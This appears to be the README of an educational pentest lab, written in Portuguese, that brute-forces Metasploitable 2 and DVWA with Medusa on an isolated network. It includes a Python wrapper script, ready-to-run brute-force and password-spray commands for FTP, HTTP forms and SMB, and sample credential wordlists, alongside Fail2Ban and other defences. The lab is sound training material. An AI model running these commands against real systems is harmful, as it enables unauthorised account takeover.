<div align="center">

<img src="https://capsule-render.vercel.app/api?type=waving&height=200&color=gradient&customColorList=0:1F9BD4,50:2E75B6,100:16265F&text=kali_medusa&fontColor=ffffff&fontSize=56&fontAlignY=38&desc=Laboratório%20de%20Auditoria%20Ofensiva%20com%20Kali%20Linux%20%2B%20Medusa&descAlignY=58&descSize=15" width="100%"/>

[![Python](https://img.shields.io/badge/Python-3776AB?style=for-the-badge&logo=python&logoColor=white)](https://python.org)
[![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kalilinux&logoColor=white)](https://kali.org)
[![Segurança Ofensiva](https://img.shields.io/badge/Segurança-Ofensiva-D71F00?style=for-the-badge)](.)

[![Ambiente](https://img.shields.io/badge/Ambiente-VirtualBox%20Host--Only-1F9BD4?style=flat-square)](.)
[![Alvo](https://img.shields.io/badge/Alvo-Metasploitable%202-D71F00?style=flat-square)](.)
[![Fins](https://img.shields.io/badge/Fins-Educacionais%20%2F%20Auditoria-27ae60?style=flat-square)](.)
[![Kali](https://img.shields.io/badge/Kali%20Linux-2024.1+-557C94?style=flat-square&logo=kalilinux&logoColor=white)](.)

</div>

---

> ⚠️ **DISCLAIMER OBRIGATÓRIO**
>
> Este projeto documenta técnicas de auditoria de segurança ofensiva em **ambiente completamente isolado** (rede host-only, sem acesso à internet ou redes externas). **Toda e qualquer técnica documentada aqui é ilegal se aplicada a sistemas sem autorização explícita por escrito do proprietário.** Este material é exclusivamente para fins de aprendizado, certificações (OSCP, CEH, CompTIA Security+) e laboratórios de pentest autorizados. O autor não endossa nem se responsabiliza por uso indevido.

---

## 🎯 Sobre o Projeto

**kali_medusa** é um laboratório completo de **auditoria de segurança ofensiva** que documenta ataques de força bruta de senha utilizando o **Medusa** — um dos mais rápidos e modulares brute-force crackers disponíveis no Kali Linux. O ambiente usa **Metasploitable 2** como alvo intencional (VM projetada para ser vulnerável).

O projeto inclui um helper Python interativo (`medusa_helper.py`) que abstrai a complexidade das flags do Medusa, permitindo que estudantes se concentrem no aprendizado dos conceitos em vez da sintaxe da ferramenta.

---

## 🏗️ Arquitetura do Laboratório

<div align="center">

```
┌─────────────────────────────────────────────────────────────┐
│                 VIRTUALBOX — REDE HOST-ONLY                  │
│                    (192.168.56.0/24)                         │
│                                                              │
│  ┌──────────────────────┐    ┌──────────────────────────┐    │
│  │    ATACANTE          │    │    ALVO VULNERÁVEL        │    │
│  │                      │    │                          │    │
│  │  Kali Linux 2024     │───►│  Metasploitable 2        │    │
│  │  192.168.56.101      │    │  192.168.56.102          │    │
│  │                      │    │                          │    │
│  │  • Medusa            │    │  Serviços abertos:       │    │
│  │  • medusa_helper.py  │    │  • FTP (21)              │    │
│  │  • Wordlists custom  │    │  • HTTP/DVWA (80)        │    │
│  │                      │    │  • SMB (445)             │    │
│  └──────────────────────┘    │  • SSH (22)              │    │
│                              └──────────────────────────┘    │
│                                                              │
│  ❌ SEM ACESSO À INTERNET — COMPLETAMENTE ISOLADO            │
└─────────────────────────────────────────────────────────────┘
```

</div>

---

## 🔧 medusa_helper.py — Menu Interativo

<details>
<summary><strong>📄 Código completo do helper</strong></summary>

```python
#!/usr/bin/env python3
"""
medusa_helper.py — Interface interativa para o Medusa
Elimina a necessidade de lembrar flags complexas.
FINS EXCLUSIVAMENTE EDUCACIONAIS — AMBIENTE ISOLADO APENAS.
"""

import subprocess
import sys
import os

# Configurações do laboratório
ALVO_DEFAULT     = "192.168.56.102"
USERS_FILE       = "wordlists/users.txt"
PASSWORDS_FILE   = "wordlists/passwords.txt"

MODULOS = {
    "1": ("FTP",  "ftp",  21),
    "2": ("HTTP (Form — DVWA)", "http", 80),
    "3": ("SMB",  "smbnt", 445),
    "4": ("SSH",  "ssh",   22),
    "5": ("Telnet", "telnet", 23),
}

def cabecalho():
    print("\n" + "="*55)
    print("       🐍  MEDUSA HELPER — kali_medusa Lab  🐍")
    print("       ⚠️   SOMENTE EM AMBIENTE ISOLADO        ")
    print("="*55)

def selecionar_modulo():
    print("\n📋 Módulos disponíveis:")
    for k, (nome, _, porta) in MODULOS.items():
        print(f"  [{k}] {nome} (porta {porta})")
    escolha = input("\nEscolha o módulo [1-5]: ").strip()
    return MODULOS.get(escolha)

def construir_comando(modulo, alvo, extra_flags=""):
    nome, mod, porta = modulo
    cmd = [
        "medusa",
        "-h", alvo,
        "-U", USERS_FILE,
        "-P", PASSWORDS_FILE,
        "-M", mod,
        "-t", "4",       # threads paralelas
        "-f",            # parar ao encontrar primeiro match
        "-v", "6",       # verbosidade detalhada
    ]
    if mod == "http":
        cmd += [
            "-m", "FORM:/dvwa/login.php:username=^USER^&password=^PASS^"
                  "&Login=Login:Login failed"
        ]
    if extra_flags:
        cmd += extra_flags.split()
    return cmd

def executar_ataque(cmd, modulo_nome):
    print(f"\n[*] Iniciando ataque {modulo_nome}...")
    print(f"[*] Comando: {' '.join(cmd)}\n")
    print("-" * 55)

    resultado = subprocess.run(cmd, capture_output=False, text=True)

    print("-" * 55)
    if resultado.returncode == 0:
        print("[+] Varredura concluída. Verifique credenciais acima.")
    else:
        print("[-] Falha na execução. Verifique se o alvo está acessível.")

def main():
    cabecalho()
    alvo = input(f"\n🎯 IP do alvo [{ALVO_DEFAULT}]: ").strip() or ALVO_DEFAULT

    modulo = selecionar_modulo()
    if not modulo:
        print("[-] Módulo inválido.")
        sys.exit(1)

    confirmar = input(f"\n⚠️  Confirma ataque a {alvo} via {modulo[0]}? [s/N]: ")
    if confirmar.lower() != "s":
        print("[*] Operação cancelada.")
        sys.exit(0)

    cmd = construir_comando(modulo, alvo)
    executar_ataque(cmd, modulo[0])

if __name__ == "__main__":
    main()
```

</details>

---

## ⚔️ Módulos de Ataque

### Módulo 1 — Ataque FTP

<details>
<summary><strong>Detalhes técnicos — FTP Brute Force</strong></summary>

FTP (porta 21) no Metasploitable 2 não possui proteção contra força bruta por padrão, tornando-o vulnerável a ataques de dicionário.

```bash
# Comando gerado pelo medusa_helper.py:
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt \
       -M ftp -t 4 -f -v 6

# Saída esperada (credencial descoberta):
# ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

**Lições aprendidas:**
- FTP transmite credenciais em texto claro (capturável com Wireshark)
- Usar SFTP (SSH) em vez de FTP em produção
- Implementar Fail2Ban para bloquear IPs após N tentativas falhas

</details>

### Módulo 2 — Ataque HTTP (DVWA)

<details>
<summary><strong>Detalhes técnicos — Form Brute Force via DVWA</strong></summary>

**DVWA** (Damn Vulnerable Web Application) simula formulários de login vulneráveis. O Medusa usa o módulo `http` com parâmetros do formulário.

```bash
# Ataque ao formulário de login do DVWA:
medusa -h 192.168.56.102 \
       -U wordlists/users.txt \
       -P wordlists/passwords.txt \
       -M http \
       -m "FORM:/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" \
       -t 2 -f -v 6
```

**Diferencial educacional:**
- Entender como tokens CSRF protegem formulários
- Rate limiting como defesa primária
- Logs de aplicação para detectar padrões de brute force

</details>

### Módulo 3 — Ataque SMB (Active Directory)

<details>
<summary><strong>Detalhes técnicos — SMB / Password Spraying</strong></summary>

SMB (porta 445) é alvo comum em ambientes Windows/Active Directory. Diferente de brute force puro, **password spraying** testa uma senha contra muitos usuários para evitar bloqueio de conta.

```bash
# Medusa SMB — simulação de password spray:
medusa -h 192.168.56.102 \
       -U wordlists/users.txt \
       -p "Password123" \         # senha única testada em todos os usuários
       -M smbnt \
       -t 1 -v 6                  # 1 thread para evitar bloqueio

# Equivalente ao comando manual:
# medusa -h TARGET -U users.txt -P pass.txt -M smbnt -t 4 -f
```

**Defesas críticas:**
- Fine-grained password policies no AD
- Smart lockout do Azure AD / Microsoft Entra
- Monitoramento de Event ID 4625 (logon falho) no SIEM

</details>

---

## 📋 Wordlists Otimizadas

```
wordlists/
├── users.txt        ← Usuários padrão de sistemas Linux/Windows vulneráveis
└── passwords.txt    ← Senhas comuns + defaults de fabricantes
```

### users.txt (amostra)

```
admin
root
msfadmin
user
test
administrator
www-data
postgres
ftp
guest
```

### passwords.txt (amostra — senhas de exemplo educacional)

```
admin
password
123456
msfadmin
root
toor
letmein
qwerty
```

---

## 🛡️ Contramedidas e Defesas

<div align="center">

| Ataque | Ferramenta de Defesa | Configuração Recomendada |
|---|---|---|
| Brute Force FTP | Fail2Ban | 5 tentativas → ban 1h |
| Form Brute Force | Rate Limiting + CAPTCHA | 10 req/min por IP |
| SMB Password Spray | AD Smart Lockout | 10 falhas → 30min bloqueio |
| Qualquer brute force | MFA/2FA | TOTP obrigatório |
| Rede interna | Segmentação VLANs | Isolamento de segmentos |

</div>

### Configuração do Fail2Ban (exemplo prático)

```ini
# /etc/fail2ban/jail.local
[sshd]
enabled  = true
port     = ssh
maxretry = 5
bantime  = 3600    ; 1 hora em segundos
findtime = 600     ; janela de 10 minutos

[vsftpd]
enabled  = true
port     = ftp
maxretry = 3
bantime  = 7200
```

---

## 🗂️ Estrutura do Repositório

```
kali_medusa/
├── medusa_helper.py         ← Menu interativo principal
├── wordlists/
│   ├── users.txt            ← Lista de usuários para testes
│   └── passwords.txt        ← Lista de senhas para testes
├── docs/
│   ├── setup_lab.md         ← Guia de configuração do laboratório VirtualBox
│   ├── mod_ftp.md           ← Documentação do módulo FTP
│   ├── mod_http_dvwa.md     ← Documentação do módulo HTTP/DVWA
│   └── mod_smb.md           ← Documentação do módulo SMB
├── screenshots/             ← Evidências de auditoria (uso educacional)
├── requirements.txt
└── README.md
```

---

## 🚀 Setup do Laboratório

```bash
# 1. Instalar VirtualBox
# Download: https://www.virtualbox.org/wiki/Downloads

# 2. Baixar VMs
# Kali Linux: https://www.kali.org/get-kali/#kali-virtual-machines
# Metasploitable 2: https://sourceforge.net/projects/metasploitable/

# 3. Configurar rede Host-Only nas duas VMs (VirtualBox):
#    Configurações → Rede → Adaptador 1 → Host-Only Adapter

# 4. Verificar conectividade
ping 192.168.56.102   # a partir do Kali

# 5. Clonar este repositório no Kali
git clone https://github.com/fassir/kali_medusa.git
cd kali_medusa
pip install -r requirements.txt

# 6. Executar o helper
python3 medusa_helper.py
```

---

## 🛠️ Stack Tecnológica

<div align="center">

[![My Skills](https://skillicons.dev/icons?i=python,linux&theme=dark)](https://skillicons.dev)

</div>

[![Kali Linux](https://img.shields.io/badge/Kali_Linux-2024.1+-557C94?style=flat-square&logo=kalilinux&logoColor=white)](.)
[![Medusa](https://img.shields.io/badge/Medusa-Brute%20Force%20Tool-D71F00?style=flat-square)](.)
[![Python](https://img.shields.io/badge/Python-3.10+-3776AB?style=flat-square&logo=python&logoColor=white)](.)
[![VirtualBox](https://img.shields.io/badge/VirtualBox-Host--Only-183A61?style=flat-square&logo=virtualbox&logoColor=white)](.)
[![Metasploitable](https://img.shields.io/badge/Metasploitable%202-Alvo%20Vulnerável-E74C3C?style=flat-square)](.)
[![Fail2Ban](https://img.shields.io/badge/Fail2Ban-Defesa-27ae60?style=flat-square)](.)

---

## 👤 Autor

<div align="center">

| | |
|---|---|
| **Nome** | Fabio Piassi |
| **LinkedIn** | [linkedin.com/in/fabio-piassi](https://linkedin.com/in/fabio-piassi) |
| **GitHub** | [github.com/fassir](https://github.com/fassir) |

</div>

---

<div align="center">

<img src="https://capsule-render.vercel.app/api?type=waving&height=120&color=gradient&customColorList=0:16265F,50:2E75B6,100:1F9BD4&section=footer" width="100%"/>

*Desenvolvido por [Fabio Piassi](https://github.com/fassir) • kali_medusa — Laboratório de auditoria ofensiva educacional*

</div>
